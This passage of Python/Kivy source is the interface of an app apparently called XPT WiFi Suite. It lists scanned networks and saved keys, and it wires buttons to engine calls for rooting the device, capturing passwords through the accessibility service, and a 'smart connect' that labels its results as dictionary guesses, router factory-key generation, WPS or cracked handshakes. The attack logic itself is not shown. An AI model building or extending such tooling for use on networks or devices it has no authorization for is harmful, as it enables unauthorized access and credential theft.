CARD = (0.071, 0.094, 0.122, 1)
CYAN = (0.0, 0.898, 1.0, 1)
MAGENTA = (1.0, 0.180, 0.592, 1)
LIME = (0.224, 1.0, 0.078, 1)
AMBER = (1.0, 0.702, 0.0, 1)
VIOLET = (0.643, 0.337, 1.0, 1)
TEXT = (0.902, 0.929, 0.953, 1)
MUTED = (0.478, 0.541, 0.600, 1)
SEC_COLORS = {"WPA3": LIME, "WPA2": CYAN, "WPA": AMBER, "WEP": AMBER,
              "OPEN": MAGENTA}

Window.clearcolor = BG
Window.softinput_mode = "below_target"


class Toast(Label):
    """Transient bottom flash."""

    _instance: "Toast | None" = None

    @classmethod
    def push(cls, message: str) -> None:
        if cls._instance is None:
            return
        cls._instance.text = message
        Animation.cancel_all(cls._instance)
        cls._instance.opacity = 1
        Animation(opacity=0, duration=2.6, t="in_quad").start(cls._instance)

    def __init__(self, **kwargs: Any) -> None:
        super().__init__(text="", font_size=sp(12), color=CYAN, **kwargs)
        self.opacity = 0
        Toast._instance = self


class NeonButton(ButtonBehavior, Label):
    """Flat neon-outlined action button."""

    accent = ListProperty(CYAN)

    def __init__(self, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.bold = True
        self.font_size = sp(14)
        self.color = self.accent
        with self.canvas.before:
            self._fill = Color(*CARD)
            self._rect = RoundedRectangle(radius=[dp(6)])
            self._lc = Color(*self.accent[:3], 0.85)
            self._line = Line(width=dp(1.4), rounded_rectangle=(0, 0, 0, 0, dp(6)))
        self.bind(pos=self._sync, size=self._sync, accent=self._sync_accent)

    def _sync(self, *_: Any) -> None:
        self._rect.pos, self._rect.size = self.pos, self.size
        self._line.rounded_rectangle = (self.x, self.y, self.width,
                                        self.height, dp(6))

    def _sync_accent(self, *_: Any) -> None:
        self.color = self.accent
        self._lc.rgba = self.accent[:3] + [0.85]

    def on_press(self) -> None:
        self._fill.rgba = self.accent[:3] + [0.18]
        self._line.width = dp(2.6)

    def on_release(self) -> None:
        self._fill.rgba = CARD
        self._line.width = dp(1.4)


class SignalBars(Widget):
    """Five-segment RSSI meter."""

    value = NumericProperty(0)

    def __init__(self, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.size_hint = (None, None)
        self.size = (dp(52), dp(22))
        with self.canvas:
            self._colors = [Color(*MUTED) for _ in range(5)]
            self._bars = [Line(width=dp(1.5),
                               rounded_rectangle=(0, 0, 0, 0, dp(1)))
                          for _ in range(5)]
        self.bind(pos=self._sync, size=self._sync, value=self._paint)

    def _tint(self) -> tuple[float, ...]:
        return LIME if self.value >= 70 else CYAN if self.value >= 40 else MAGENTA

    def _sync(self, *_: Any) -> None:
        step = self.width / 5.0
        for idx, bar in enumerate(self._bars):
            bar.rounded_rectangle = (self.x + idx * step, self.y,
                                     step * 0.62, self.height, dp(1))
        self._paint()

    def _paint(self, *_: Any) -> None:
        lit, tint = int(self.value / 20.0 + 0.5), self._tint()
        for idx, color in enumerate(self._colors):
            color.rgba = (tint if idx < lit
                          else (MUTED[0], MUTED[1], MUTED[2], 0.35))


class Chip(Label):
    """Small tag."""

    def __init__(self, label: str, tint: tuple[float, ...], **kwargs: Any) -> None:
        super().__init__(text=label, **kwargs)
        self.size_hint = (None, None)
        self.font_size = sp(10)
        self.bold = True
        self.color = tint
        self.padding = (dp(7), dp(3))
        with self.canvas.before:
            self._c = Color(*tint[:3], 0.13)
            self._r = RoundedRectangle(radius=[dp(3)])
        self.bind(pos=self._sync, size=self._sync)

    def _sync(self, *_: Any) -> None:
        self._r.pos, self._r.size = self.pos, self.size


class NetworkCard(ButtonBehavior, BoxLayout):
    """One access point, clickable for full diagnostics and saved credential lookup."""

    def __init__(
        self,
        data: dict[str, Any],
        on_select: Any = None,
        has_saved_key: bool = False,
        **kwargs: Any,
    ) -> None:
        super().__init__(orientation="vertical", **kwargs)
        self.data = data
        self._on_select = on_select
        self.size_hint_y = None
        self.height = dp(96)
        self.padding = dp(12)
        self.spacing = dp(6)
        tint = SEC_COLORS.get(data.get("security", "OPEN"), CYAN)
        with self.canvas.before:
            self._c = Color(*CARD)
            self._r = RoundedRectangle(radius=[dp(8)])
            self._bc = Color(*tint[:3], 0.9)
            self._stripe = RoundedRectangle(radius=[dp(2)])
        self.bind(pos=self._sync, size=self._sync)

        top = BoxLayout(size_hint_y=None, height=dp(24), spacing=dp(8))
        ssid = Label(text=str(data.get("ssid", "<hidden>")), bold=True,
                     font_size=sp(15), color=TEXT, halign="left",
                     valign="middle", shorten=True, shorten_from="right")
        ssid.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        top.add_widget(ssid)
        if has_saved_key:
            top.add_widget(Chip("SAVED", LIME))
        top.add_widget(Chip(str(data.get("security", "OPEN")), tint))
        self.add_widget(top)

        ch = data.get("channel") or "-"
        band = data.get("band") or ""
        band_txt = (" (%s)" % band) if band else ""
        meta = Label(
            text="%s   ch %s%s" % (data.get("bssid") or "unknown bssid", ch, band_txt),
            font_size=sp(11), color=MUTED, halign="left", valign="middle",
            shorten=True, shorten_from="right",
        )
        meta.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        self.add_widget(meta)

        sig = int(data.get("signal", 0))
        rssi = data.get("rssi")
        sig_txt = "%d%% (%d dBm)" % (sig, int(rssi)) if rssi is not None else "%d%%" % sig
        bottom = BoxLayout(size_hint_y=None, height=dp(24), spacing=dp(8))
        bottom.add_widget(SignalBars(value=sig))
        sig_lbl = Label(text=sig_txt, font_size=sp(11), color=tint,
                        halign="left", valign="middle")
        sig_lbl.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        bottom.add_widget(sig_lbl)
        hint_lbl = Label(text="tap for details", font_size=sp(9), color=MUTED,
                         size_hint_x=None, width=dp(86), halign="right",
                         valign="middle")
        hint_lbl.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        bottom.add_widget(hint_lbl)
        self.add_widget(bottom)

    def _sync(self, *_: Any) -> None:
        self._r.pos, self._r.size = self.pos, self.size
        self._stripe.pos = (self.x, self.y + dp(8))
        self._stripe.size = (dp(3), max(0.0, self.height - dp(16)))

    def on_press(self) -> None:
        self._c.rgba = (0.105, 0.145, 0.190, 1)

    def on_release(self) -> None:
        self._c.rgba = CARD
        if self._on_select is not None:
            try:
                self._on_select(self.data)
            except Exception as exc:  # noqa: BLE001
                Toast.push("Could not open details: %s" % str(exc)[:60])


class CredentialCard(ButtonBehavior, BoxLayout):
    """Saved profile, tap to copy."""

    def __init__(self, data: dict[str, Any], **kwargs: Any) -> None:
        super().__init__(orientation="vertical", **kwargs)
        self.size_hint_y = None
        self.height = dp(84)
        self.padding = dp(12)
        self.spacing = dp(4)
        self._password = str(data.get("password", ""))
        with self.canvas.before:
            self._c = Color(*CARD)
            self._r = RoundedRectangle(radius=[dp(8)])
        self.bind(pos=self._sync, size=self._sync)

        ssid_lbl = Label(text=str(data.get("ssid", "<hidden>")), bold=True,
                         font_size=sp(15), color=TEXT, halign="left",
                         valign="middle", size_hint_y=None, height=dp(24),
                         shorten=True, shorten_from="right")
        ssid_lbl.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        self.add_widget(ssid_lbl)

        pw_lbl = Label(text=self._password, font_size=sp(13), color=CYAN,
                       halign="left", valign="middle", shorten=True,
                       shorten_from="right")
        pw_lbl.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        self.add_widget(pw_lbl)

        hint_lbl = Label(text="tap to copy", font_size=sp(9), color=MUTED,
                         halign="left", valign="middle",
                         size_hint_y=None, height=dp(16))
        hint_lbl.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        self.add_widget(hint_lbl)

    def _sync(self, *_: Any) -> None:
        self._r.pos, self._r.size = self.pos, self.size

    def on_release(self) -> None:
        try:
            Clipboard.copy(self._password)
            Toast.push("Key copied to clipboard")
        except Exception as exc:  # noqa: BLE001
            Toast.push("Clipboard unavailable: %s" % str(exc)[:60])


class Spinner(Widget):
    """Rotating arc shown during work."""

    def __init__(self, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.size_hint = (None, None)
        self.size = (dp(52), dp(52))
        self._angle = 0.0
        with self.canvas:
            Color(*MUTED[:3], 0.2)
            self._ring = Line(circle=(0, 0, dp(20), 0, 360), width=dp(2))
            PushMatrix()
            self._rot = Rotate(angle=0, origin=self.center)
            Color(*CYAN)
            self._arc = Line(circle=(0, 0, dp(20), 0, 100), width=dp(3))
            PopMatrix()
        self.bind(pos=self._sync, size=self._sync)

    def _sync(self, *_: Any) -> None:
        self._ring.circle = (self.center_x, self.center_y, dp(20), 0, 360)
        self._arc.circle = (self.center_x, self.center_y, dp(20), 0, 100)
        self._rot.origin = self.center

    def start(self) -> None:
        Clock.schedule_interval(self._spin, 1 / 60.0)

    def stop(self) -> None:
        Clock.unschedule(self._spin)

    def _spin(self, dt: float) -> None:
        self._angle = (self._angle + dt * 320) % 360
        self._rot.angle = self._angle


class Modal(ModalView):
    """Dialog with an optional extra action."""

    def __init__(self, title: str, body: str, accent: tuple[float, ...] = CYAN,
                 extra: tuple[str, Any] | None = None, **kwargs: Any) -> None:
        super().__init__(size_hint=(0.90, None), height=dp(330),
                         auto_dismiss=True, **kwargs)
        self.background_color = (0, 0, 0, 0.72)
        panel = BoxLayout(orientation="vertical", padding=dp(20), spacing=dp(10))
        with panel.canvas.before:
            Color(*PANEL)
            self._r = RoundedRectangle(radius=[dp(10)])
            Color(*accent[:3], 0.9)
            self._l = Line(width=dp(1.4), rounded_rectangle=(0, 0, 0, 0, dp(10)))
        panel.bind(pos=lambda w, *_: self._draw(w),
                   size=lambda w, *_: self._draw(w))

        title_lbl = Label(text=title.upper(), bold=True, font_size=sp(14),
                          color=accent, size_hint_y=None, height=dp(24),
                          halign="left", valign="middle")
        title_lbl.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        panel.add_widget(title_lbl)

        body_scroll = ScrollView(do_scroll_x=False, bar_width=dp(2))
        body_lbl = Label(text=body, font_size=sp(12), color=TEXT,
                         halign="left", valign="top", size_hint_y=None)
        body_lbl.bind(
            width=lambda w, width: setattr(w, "text_size", (width, None)),
            texture_size=lambda w, ts: setattr(w, "height", max(ts[1], dp(40))),
        )
        body_scroll.add_widget(body_lbl)
        panel.add_widget(body_scroll)

        if extra is not None:
            label, callback = extra
            button = NeonButton(text=label, accent=accent,
                                size_hint_y=None, height=dp(42))

            def _run_extra(*_: Any) -> None:
                self.dismiss()
                try:
                    callback()
                except Exception as cb_exc:  # noqa: BLE001
                    Toast.push("Action failed: %s" % str(cb_exc)[:80])

            button.bind(on_release=_run_extra)
            panel.add_widget(button)
        close = NeonButton(text="DISMISS", accent=MUTED, size_hint_y=None,
                           height=dp(38))
        close.bind(on_release=lambda *_: self.dismiss())
        panel.add_widget(close)
        self.add_widget(panel)

    def _draw(self, widget: Widget) -> None:
        self._r.pos, self._r.size = widget.pos, widget.size
        self._l.rounded_rectangle = (widget.x, widget.y, widget.width,
                                     widget.height, dp(10))


class SavePasswordModal(ModalView):
    """Save a known Wi-Fi password locally for a scanned network."""

    def __init__(
        self,
        ssid: str,
        on_save: Any,
        initial_password: str = "",
        **kwargs: Any,
    ) -> None:
        super().__init__(size_hint=(0.90, None), height=dp(290),
                         auto_dismiss=True, **kwargs)
        self.background_color = (0, 0, 0, 0.72)
        panel = BoxLayout(orientation="vertical", padding=dp(20), spacing=dp(10))
        with panel.canvas.before:
            Color(*PANEL)
            self._r = RoundedRectangle(radius=[dp(10)])
            Color(*LIME[:3], 0.9)
            self._l = Line(width=dp(1.4), rounded_rectangle=(0, 0, 0, 0, dp(10)))
        panel.bind(pos=lambda w, *_: self._draw(w),
                   size=lambda w, *_: self._draw(w))

        title = Label(text="SAVE LOCAL PASSWORD", bold=True, font_size=sp(14),
                      color=LIME, size_hint_y=None, height=dp(24),
                      halign="left", valign="middle")
        title.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        panel.add_widget(title)

        sub = Label(
            text="Store a password you already know for %s locally on this device." % ssid,
            font_size=sp(11), color=MUTED, size_hint_y=None, height=dp(36),
            halign="left", valign="middle",
        )
        sub.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        panel.add_widget(sub)

        self.pw_input = TextInput(
            text=initial_password,
            hint_text="Enter known Wi-Fi password",
            multiline=False,
            size_hint_y=None,
            height=dp(44),
            background_color=CARD,
            foreground_color=TEXT,
            cursor_color=CYAN,
            font_size=sp(14),
            padding=(dp(10), dp(10)),
        )
        panel.add_widget(self.pw_input)

        save_btn = NeonButton(text="SAVE PASSWORD", accent=LIME,
                              size_hint_y=None, height=dp(42))

        def _do_save(*_: Any) -> None:
            pw = self.pw_input.text.strip()
            if not pw:
                Toast.push("Enter a password first")
                return
            self.dismiss()
            try:
                on_save(pw)
            except Exception as exc:  # noqa: BLE001
                Toast.push("Save failed: %s" % str(exc)[:60])

        save_btn.bind(on_release=_do_save)
        panel.add_widget(save_btn)

        cancel_btn = NeonButton(text="CANCEL", accent=MUTED,
                                size_hint_y=None, height=dp(38))
        cancel_btn.bind(on_release=lambda *_: self.dismiss())
        panel.add_widget(cancel_btn)
        self.add_widget(panel)

    def _draw(self, widget: Widget) -> None:
        self._r.pos, self._r.size = widget.pos, widget.size
        self._l.rounded_rectangle = (widget.x, widget.y, widget.width,
                                     widget.height, dp(10))


class NetworkDetailsModal(ModalView):
    """Interactive details modal for a scanned Wi-Fi network."""

    def __init__(
        self,
        network: dict[str, Any],
        saved_entry: dict[str, Any] | None,
        on_decode_qr: Any,
        on_save_local: Any,
        on_open_wifi: Any = None,
        on_connect: Any = None,
        on_smart_connect: Any = None,
        **kwargs: Any,
    ) -> None:
        has_pw = bool(saved_entry and saved_entry.get("password"))
        btn_count = 3 if has_pw else (6 if on_open_wifi is not None else 5)
        height = dp(245 + btn_count * 46)
        super().__init__(size_hint=(0.92, None), height=min(height, dp(560)),
                         auto_dismiss=True, **kwargs)
        self.background_color = (0, 0, 0, 0.72)

        sec = str(network.get("security") or "OPEN")
        accent = SEC_COLORS.get(sec, CYAN)
        ssid = str(network.get("ssid") or "<hidden>")
        bssid = str(network.get("bssid") or "unknown")
        sig = int(network.get("signal", 0))
        rssi = network.get("rssi")
        if rssi is None:
            rssi = int(sig / 2 - 100)
        quality = _signal_quality_label(sig)
        channel = str(network.get("channel") or "-")
        freq = int(network.get("frequency") or 0)
        band = str(network.get("band") or _freq_to_band(freq))
        chan_line = "Channel %s" % channel
        if freq:
            chan_line += " (%d MHz%s)" % (freq, (", %s" % band) if band else "")
        elif band:
            chan_line += " (%s)" % band

        source_labels = {
            "qr": "QR decoded",
            "manual": "Saved locally",
            "import": "Imported profile",
            "windows": "Windows WLAN profile",
            "root": "Authorized root store",
            "linux": "NetworkManager profile",
            "macos": "macOS Keychain",
            "dictionary": "Smart connect (guessed)",
            "keygen": "Router factory-key generator",
            "wps": "WPS (no password)",
            "crack": "Captured handshake + wordlist",
            "owe": "Enhanced Open (no password)",
            "open": "Open network (no password)",
        }

        if has_pw and saved_entry is not None:
            pw = str(saved_entry["password"])
            src = source_labels.get(str(saved_entry.get("source") or ""), "Saved on device")
            cred_block = "Saved password (%s):\n%s" % (src, pw)
        elif saved_entry is not None and saved_entry.get("status") == "ENCRYPTED":
            pw = ""
            cred_block = (
                "Saved password:\nEncrypted at rest by Android Keystore.\n"
                "Use DECODE QR SCREENSHOT on your Settings > Wi-Fi > Share QR, "
                "or save the known password locally below."
            )
        else:
            pw = ""
            cred_block = (
                "Saved password:\nNot saved on this device.\n"
                "Decode your own shared Wi-Fi QR screenshot or save a known "
                "password locally below."
            )

        body = (
            "BSSID: %s\n"
            "Security: %s\n"
            "Signal: %d%% (%d dBm — %s)\n"
            "Radio: %s\n\n"
            "%s"
        ) % (bssid, sec, sig, int(rssi), quality, chan_line, cred_block)

        panel = BoxLayout(orientation="vertical", padding=dp(20), spacing=dp(8))
        with panel.canvas.before:
            Color(*PANEL)
            self._r = RoundedRectangle(radius=[dp(10)])
            Color(*accent[:3], 0.9)
            self._l = Line(width=dp(1.4), rounded_rectangle=(0, 0, 0, 0, dp(10)))
        panel.bind(pos=lambda w, *_: self._draw(w),
                   size=lambda w, *_: self._draw(w))

        title_lbl = Label(text=ssid, bold=True, font_size=sp(16), color=accent,
                          size_hint_y=None, height=dp(26), halign="left",
                          valign="middle", shorten=True, shorten_from="right")
        title_lbl.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        panel.add_widget(title_lbl)

        body_scroll = ScrollView(do_scroll_x=False, bar_width=dp(2))
        body_lbl = Label(text=body, font_size=sp(12), color=TEXT,
                         halign="left", valign="top", size_hint_y=None)
        body_lbl.bind(
            width=lambda w, width: setattr(w, "text_size", (width, None)),
            texture_size=lambda w, ts: setattr(w, "height", max(ts[1], dp(40))),
        )
        body_scroll.add_widget(body_lbl)
        panel.add_widget(body_scroll)

        def _safe_btn(label: str, color: tuple[float, ...], fn: Any) -> NeonButton:
            b = NeonButton(text=label, accent=color, size_hint_y=None, height=dp(40))

            def _run(*_: Any) -> None:
                self.dismiss()
                try:
                    fn()
                except Exception as cb_exc:  # noqa: BLE001
                    Toast.push("Action failed: %s" % str(cb_exc)[:70])

            b.bind(on_release=_run)
            return b

        if has_pw:
            def _copy_pw() -> None:
                try:
                    Clipboard.copy(pw)
                    Toast.push("Password copied to clipboard")
                except Exception as exc:  # noqa: BLE001
                    Toast.push("Clipboard unavailable: %s" % str(exc)[:60])

            panel.add_widget(_safe_btn("COPY PASSWORD", LIME, _copy_pw))
            if ssid != "<hidden>":
                panel.add_widget(_safe_btn("UPDATE LOCAL PASSWORD", CYAN, on_save_local))
            if on_connect is not None:
                panel.add_widget(_safe_btn("CONNECT", VIOLET, on_connect))
        else:
            if on_connect is not None:
                panel.add_widget(_safe_btn("CONNECT", VIOLET, on_connect))
            if on_smart_connect is not None:
                panel.add_widget(_safe_btn("SMART CONNECT", LIME, on_smart_connect))
            panel.add_widget(_safe_btn("DECODE QR SCREENSHOT", AMBER, on_decode_qr))
            if ssid != "<hidden>":
                panel.add_widget(_safe_btn("SAVE PASSWORD LOCALLY", LIME, on_save_local))
            if on_open_wifi is not None:
                panel.add_widget(_safe_btn("OPEN WI-FI SETTINGS", CYAN, on_open_wifi))

        close = NeonButton(text="DISMISS", accent=MUTED, size_hint_y=None,
                           height=dp(38))
        close.bind(on_release=lambda *_: self.dismiss())
        panel.add_widget(close)
        self.add_widget(panel)

    def _draw(self, widget: Widget) -> None:
        self._r.pos, self._r.size = widget.pos, widget.size
        self._l.rounded_rectangle = (widget.x, widget.y, widget.width,
                                     widget.height, dp(10))


class CapRow(BoxLayout):
    """Capability probe row."""

    def __init__(self, label: str, ok: bool, hint: str, **kwargs: Any) -> None:
        super().__init__(size_hint_y=None, height=dp(22), spacing=dp(8), **kwargs)
        tint = LIME if ok else MAGENTA
        self.add_widget(Label(text="OK" if ok else "--", font_size=sp(10),
                              bold=True, color=tint, size_hint_x=None,
                              width=dp(24), halign="left"))
        name_lbl = Label(text=label, font_size=sp(11), color=TEXT,
                         halign="left", valign="middle",
                         size_hint_x=None, width=dp(135),
                         shorten=True, shorten_from="right")
        name_lbl.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        self.add_widget(name_lbl)
        hint_lbl = Label(text="" if ok else hint, font_size=sp(10),
                         color=MUTED, halign="left", valign="middle",
                         shorten=True, shorten_from="right")
        hint_lbl.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        self.add_widget(hint_lbl)


class XPTRoot(BoxLayout):
    """Dashboard shell."""

    def __init__(self, engine: WiFiEngine, **kwargs: Any) -> None:
        super().__init__(orientation="vertical", **kwargs)
        self.engine = engine
        self._busy = False

        header = BoxLayout(orientation="vertical", size_hint_y=None,
                           height=dp(92), padding=(dp(20), dp(12)), spacing=dp(4))
        top_bar = BoxLayout(size_hint_y=None, height=dp(36), spacing=dp(8))
        brand = Label(text="XPT // WIFI SUITE", bold=True,
                      font_size=sp(21), color=CYAN,
                      halign="left", valign="middle",
                      shorten=True, shorten_from="right")
        brand.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        top_bar.add_widget(brand)
        self.btn_update = NeonButton(
            text="v%s" % APP_VERSION,
            accent=CYAN,
            size_hint=(None, None),
            size=(dp(88), dp(32)),
        )
        self.btn_update.font_size = sp(11)
        self.btn_update.bind(on_release=lambda *_: self.check_updates(silent=False))
        top_bar.add_widget(self.btn_update)
        header.add_widget(top_bar)
        self.status = Label(text="probing hardware...", font_size=sp(11),
                            color=MUTED, halign="left", valign="top")
        self.status.bind(size=lambda w, *_: setattr(w, "text_size", (w.width, None)))
        header.add_widget(self.status)
        self.add_widget(header)

        self.caps = BoxLayout(orientation="vertical", size_hint_y=None,
                              height=dp(96), padding=(dp(20), 0), spacing=dp(1))
        self.add_widget(self.caps)

        self.actions = BoxLayout(size_hint_y=None, height=dp(58),
                                 padding=(dp(20), 0), spacing=dp(10))
        self.btn_scan = NeonButton(text="SCAN NETWORKS", accent=CYAN)
        self.btn_creds = NeonButton(text="RETRIEVE KEYS", accent=MAGENTA)
        self.btn_qr = NeonButton(text="DECODE SCREENSHOT", accent=AMBER)
        self.btn_root = NeonButton(text="ROOT DEVICE", accent=LIME)
        self.btn_a11y = NeonButton(text="A11Y KEYS", accent=VIOLET)
        self.btn_scan.bind(on_release=lambda *_: self.run_job("scan"))
        self.btn_creds.bind(on_release=lambda *_: self.run_job("creds"))
        self.btn_qr.bind(on_release=lambda *_: self.run_job("qr"))
        self.btn_root.bind(on_release=lambda *_: self.run_job("root"))
        self.btn_a11y.bind(on_release=lambda *_: self.run_job("a11y"))
        for button in (self.btn_scan, self.btn_creds, self.btn_qr, self.btn_root, self.btn_a11y):
            self.actions.add_widget(button)
        self.add_widget(self.actions)

        self.spinner_row = BoxLayout(size_hint_y=None, height=dp(60))
        self.spinner = Spinner()
        self.spinner.opacity = 0
        self.spinner_row.add_widget(Widget())
        self.spinner_row.add_widget(self.spinner)
        self.spinner_row.add_widget(Widget())
        self.add_widget(self.spinner_row)

        self.scroll = ScrollView(do_scroll_x=False, bar_width=dp(3))
        self.grid = GridLayout(cols=1, spacing=dp(10), padding=dp(20),
                               size_hint_y=None)
        self.grid.bind(minimum_height=self.grid.setter("height"))
        self.scroll.add_widget(self.grid)
        self.add_widget(self.scroll)

        self.count = Label(text="0 results", font_size=sp(11), color=MUTED,
                           size_hint_y=None, height=dp(28))
        self.add_widget(self.count)
        self.toast = Toast(size_hint_y=None, height=dp(22))
        self.add_widget(self.toast)

        self.bind(width=self._relayout)
        self._relayout()
        self._pending_update: dict[str, Any] | None = None
        self._last_scan_rows: list[dict[str, Any]] = []
        if IS_ANDROID:
            # Must run on the main thread so Android's PathClassLoader resolves
            # org.xpt.QrDecoder and org.xpt.AppUpdater before worker threads start.
            self.engine.preload_android_classes()
        Clock.schedule_once(lambda dt: self.refresh_caps(), 0.3)
        if IS_ANDROID:
            Clock.schedule_once(lambda dt: self.engine.request_permissions(), 0.8)
        Clock.schedule_once(lambda dt: self.check_updates(silent=True), 1.8)

    def _relayout(self, *_: Any) -> None:
        wide = self.width >= dp(760)
        self.actions.orientation = "horizontal" if wide else "vertical"
        self.actions.height = dp(58) if wide else dp(186)
        self.grid.cols = max(1, int(self.width // dp(340)))

    def refresh_caps(self) -> None:
        def _probe() -> None:
            try:
                rows = self.engine.diagnostics()
            except Exception as exc:  # noqa: BLE001
                rows = [("diagnostics", False, str(exc)[:80])]
            finally:
                self.engine._jnius_detach()
            Clock.schedule_once(lambda dt, r=rows: self._apply_caps(r))

        threading.Thread(target=_probe, daemon=True).start()

    def _apply_caps(self, rows: list[tuple[str, bool, str]]) -> None:
        try:
            self.caps.clear_widgets()
            for label, ok, hint in rows:
                self.caps.add_widget(CapRow(label, ok, hint))
            self.caps.height = dp(22 * len(rows) + 4)
            usable = sum(1 for _, ok, _ in rows if ok)
            self.set_status("%d/%d capabilities ready" % (usable, len(rows)))
        except Exception as exc:  # noqa: BLE001
            self.set_status("diagnostics error: %s" % str(exc)[:60])

    def run_job(self, kind: str) -> None:
        try:
            if self._busy:
                return
            if kind == "scan":
                remaining = self.engine.cooldown_remaining()
                if remaining:
                    Toast.push("Scan cooling down (%ds)" % remaining)
                    return
            self._busy = True
            for button in (self.btn_scan, self.btn_creds, self.btn_qr, self.btn_root, self.btn_a11y):
                button.disabled = True
            self.spinner.opacity = 1
            self.spinner.start()
            self.set_status("working...")
            threading.Thread(target=self._worker, args=(kind,), daemon=True).start()
        except Exception as exc:  # noqa: BLE001
            self._busy = False
            for button in (self.btn_scan, self.btn_creds, self.btn_qr, self.btn_root, self.btn_a11y):
                button.disabled = False
            self.spinner.stop()
            self.spinner.opacity = 0
            self.set_status("error")
            Modal("Operation failed", str(exc), MAGENTA).open()

    def _worker(self, kind: str) -> None:
        try:
            if kind == "scan":
                payload: Any = self.engine.scan()
            elif kind == "creds":
                payload = self.engine.credentials()
            elif kind == "connect":
                ssid_c, pw_c, sec_c = getattr(
                    self, "_pending_connect", ("", None, "WPA2"))
                payload = self.engine.connect_to_network(
                    ssid_c,
                    pw_c if str(sec_c).upper() not in ("OPEN", "OWE") else None,
                    security=sec_c)
            elif kind == "smartconnect":
                ssid_s, _pw_s, sec_s = getattr(
                    self, "_pending_connect", ("", None, "WPA2"))
                bssid_s = str(getattr(self, "_pending_bssid", "") or "")
                payload = self.engine.access_network(
                    ssid_s, bssid=bssid_s, security=sec_s)
            elif kind == "qr":
                payload = self.engine.decode_latest_screenshot()
            elif kind == "a11y":
                try:
                    self.engine.open_accessibility_settings()
                except Exception:  # noqa: BLE001
                    pass
                payload = self.engine.captured_accessibility_passwords()
            else:
                payload = self.engine.attempt_root()
            Clock.schedule_once(lambda dt, p=payload: self._done(kind, p, None))
        except PrivilegeRequired as exc:
            err: Exception = exc
            Clock.schedule_once(lambda dt, e=err: self._done(kind, None, (e, "priv")))
        except Exception as exc:  # noqa: BLE001
            err = exc
            Clock.schedule_once(lambda dt, e=err: self._done(kind, None, (e, "err")))
        finally:
            self.engine._jnius_detach()

    def _done(self, kind: str, payload: Any,
              error: tuple[Exception, str] | None) -> None:
        self._busy = False
        for button in (self.btn_scan, self.btn_creds, self.btn_qr, self.btn_root, self.btn_a11y):
            button.disabled = False
        self.spinner.stop()
        self.spinner.opacity = 0

        try:
            if error is not None:
                exc, mode = error
                self.set_status("blocked")
                if mode == "priv" and IS_WINDOWS:
                    Modal("Elevation needed", str(exc), MAGENTA,
                          extra=("RESTART AS ADMIN", self._elevate)).open()
                elif mode == "priv":
                    Modal("Root not available", str(exc), MAGENTA,
                          extra=("DECODE SCREENSHOT",
                                 lambda: self.run_job("qr"))).open()
                else:
                    extra_btn = (
                        ("OPEN LOCATION SETTINGS",
                         self.engine.open_location_settings)
                        if IS_ANDROID else None
                    )
                    Modal("Operation failed", str(exc), MAGENTA,
                          extra=extra_btn).open()
                return

            if kind == "root":
                if isinstance(payload, dict) and payload.get("ok"):
                    self.refresh_caps()
                    self.set_status("root granted")
                    Toast.push("Root access granted")
                else:
                    msg = str((payload or {}).get("message") or "Root attempt failed")
                    self.set_status("root not available")
                    Modal("Root access", msg, AMBER).open()
                return

            if kind == "qr":
                self._handle_qr_result(payload or {})
                return

            if kind in ("connect", "smartconnect"):
                result = payload or {}
                if result.get("ok"):
                    if kind == "smartconnect" and result.get("password"):
                        _sid, _p, _sec = getattr(
                            self, "_pending_connect", ("", None, "WPA2"))
                        try:
                            self.engine.save_local_credential(
                                str(result.get("ssid") or _sid),
                                str(result["password"]),
                                security=str(_sec or "WPA2"),
                                source=str(result.get("method") or "dictionary"),
                            )
                        except Exception:  # noqa: BLE001
                            pass
                    self.set_status("connected - revealing password")
                    Toast.push("Connected to %s" % result.get("ssid", ""))
                    Clock.schedule_once(lambda dt: self.run_job("creds"), 0.6)
                else:
                    detail = str(result.get("message") or "unknown error")
                    tried = result.get("attempts")
                    if isinstance(tried, list) and tried:
                        lines = ["%s: %s" % (a.get("method"), a.get("message"))
                                 for a in tried]
                        detail += "\n\nAttempts:\n" + "\n".join(lines[-6:])
                    Modal("Connect failed", detail, MAGENTA).open()
                return

            self.grid.clear_widgets()
            if kind == "scan":
                rows = payload or []
                self._last_scan_rows = rows
                self._render_scan_cards(rows)
                self.count.text = "%d networks" % len(rows)
                self.set_status("scan complete — tap a network for details")
                Toast.push("%d networks found" % len(rows))
            else:
                rows = payload or []
                src = ("accessibility" if kind == "a11y"
                       else ("root" if IS_ANDROID
                             else ("windows" if IS_WINDOWS
                                   else ("macos" if IS_MACOS else "linux"))))
                self.engine.remember_credentials(rows, source=src)
                for row in rows:
                    self.grid.add_widget(CredentialCard(row))
                self.count.text = "%d saved profiles" % len(rows)
                self.set_status(
                    "keys recovered via root" if IS_ANDROID else "keys recovered"
                )
                Toast.push("%d keys recovered" % len(rows))
        except Exception as exc:  # noqa: BLE001
            self.set_status("ui error")
            Modal("Unexpected error", str(exc), MAGENTA).open()

    def _render_scan_cards(self, rows: list[dict[str, Any]]) -> None:
        self.grid.clear_widgets()
        for row in rows:
            saved = self.engine.lookup_saved_credential(
                str(row.get("ssid") or ""),
                bssid=str(row.get("bssid") or ""),
            )
            self.grid.add_widget(
                NetworkCard(
                    row,
                    on_select=self.show_network_details,
                    has_saved_key=bool(saved and saved.get("password")),
                )
            )

    def show_network_details(self, network: dict[str, Any]) -> None:
        ssid = str(network.get("ssid") or "<hidden>")
        bssid = str(network.get("bssid") or "")
        saved = self.engine.lookup_saved_credential(ssid, bssid=bssid)

        def _open_save_modal() -> None:
            initial = str((saved or {}).get("password") or "")

            def _save(pw: str) -> None:
                self.engine.save_local_credential(
